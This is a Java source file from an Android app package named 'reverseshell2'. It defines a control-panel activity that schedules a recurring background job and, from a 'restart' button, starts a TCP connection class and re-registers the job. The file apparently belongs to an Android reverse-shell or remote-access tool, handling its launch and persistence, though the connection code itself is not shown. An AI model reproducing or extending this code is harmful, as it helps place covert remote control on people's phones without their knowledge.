package com.example.reverseshell2;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.view.View;

import androidx.appcompat.app.AppCompatActivity;

public class controlPanel extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_control_panel);
        final Activity activity = this;

        new functions(getApplicationContext()).jobScheduler(getApplicationContext());

        findViewById(R.id.uninstall).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                finish();
                Intent intent = new Intent(Intent.ACTION_DELETE);
                intent.setData(Uri.parse("package:" + getPackageName()));
                intent.putExtra(Intent.EXTRA_RETURN_RESULT, true);
                startActivityForResult(intent, 1);
            }
        });

        findViewById(R.id.restart).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                finish();
                new tcpConnection(getApplicationContext()).start();
                new functions(getApplicationContext()).jobScheduler(getApplicationContext());
            }
        });
    }
}
